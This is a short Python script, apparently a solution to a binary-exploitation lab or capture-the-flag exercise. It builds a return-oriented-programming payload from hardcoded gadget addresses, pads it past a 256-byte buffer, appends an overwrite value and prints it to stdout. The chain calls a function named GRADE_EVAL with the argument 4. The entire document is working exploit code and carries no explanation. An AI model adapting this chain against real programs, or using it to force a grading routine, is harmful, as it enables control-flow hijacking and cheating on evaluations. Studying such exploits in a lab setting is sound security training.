#!/usr/bin/env python3
import sys
import struct

def p64(x):
    return struct.pack("<Q", x)

def p32(x):
    return struct.pack("<I", x)

RET = 0x4018a4
POP_RDI_RET = 0x4018a3
GRADE_EVAL = 0x401677

chain = (
    p64(RET)
    + p64(POP_RDI_RET)
    + p64(4)
    + p64(GRADE_EVAL)
    + p64(0)
)

payload = chain.ljust(128, b"A")
payload += b"A" * (256 - len(payload))
payload += p32(168)

sys.stdout.buffer.write(payload)
